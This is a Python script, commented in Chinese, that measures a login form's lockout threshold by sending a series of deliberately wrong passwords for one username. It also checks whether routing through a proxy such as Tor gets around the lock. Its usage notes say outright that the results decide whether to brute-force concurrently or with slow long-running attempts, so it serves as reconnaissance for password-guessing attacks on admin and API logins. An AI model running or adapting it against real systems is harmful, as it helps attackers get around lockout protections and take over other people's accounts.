#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""实测登录锁阈值：顺序发错口令，找「第几次转锁 / 锁多久 / 换IP是否有效」。

用法:
  python3 lock_threshold_probe.py https://host/admin/auth/login admin
  python3 lock_threshold_probe.py https://host/api/login 13800000000 --n 8 --proxy socks5h://127.0.0.1:9050

判读:
  - 第 k 次响应码/消息变化 -> 阈值 k-1
  - 全程同一条「密码错」 -> 没有锁，直接并发
  - 带 --proxy 复测仍锁 -> 账号锁（换出口无效），走低速长跑
"""
import argparse, sys, time

import requests
import urllib3

urllib3.disable_warnings()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('url')
    ap.add_argument('username')
    ap.add_argument('--n', type=int, default=6)
    ap.add_argument('--delay', type=float, default=2.0)
    ap.add_argument('--user-field', default='username')
    ap.add_argument('--pw-field', default='password')
    ap.add_argument('--extra', default='', help='额外字段, 如 "loginType=admin"')
    ap.add_argument('--proxy', default='')
    a = ap.parse_args()

    extra = {}
    for kv in filter(None, a.extra.split(',')):
        k, v = kv.split('=', 1)
        extra[k] = v
    proxies = {'http': a.proxy, 'https': a.proxy} if a.proxy else None
    hdr = {'User-Agent': 'Mozilla/5.0', 'Content-Type': 'application/json', 'Accept': 'application/json'}

    base = None
    for i in range(a.n):
        body = {a.user_field: a.username, a.pw_field: 'Zz!Qx9#vT2@Lm%d' % i}
        body.update(extra)
        try:
            r = requests.post(a.url, json=body, headers=hdr, timeout=20, verify=False, proxies=proxies)
            try:
                j = r.json()
            except Exception:
                j = {'raw': r.text[:120]}
        except Exception as e:
            print('%d ERR %s' % (i, str(e)[:80]))
            time.sleep(a.delay)
            continue
        code = j.get('code', j.get('status'))
        msg = str(j.get('message') or j.get('msg') or j.get('raw'))[:60]
        if i == 0:
            base = (code, msg)
        print('%d http=%s code=%s msg=%s%s' % (i, r.status_code, code, msg,
                                                '' if (code, msg) == base else '   <== CHANGED'))
        time.sleep(a.delay)

    print('\n判读: 变化点之前的次数 = 阈值; 全程不变 = 无账号锁')


if __name__ == '__main__':
    sys.exit(main())
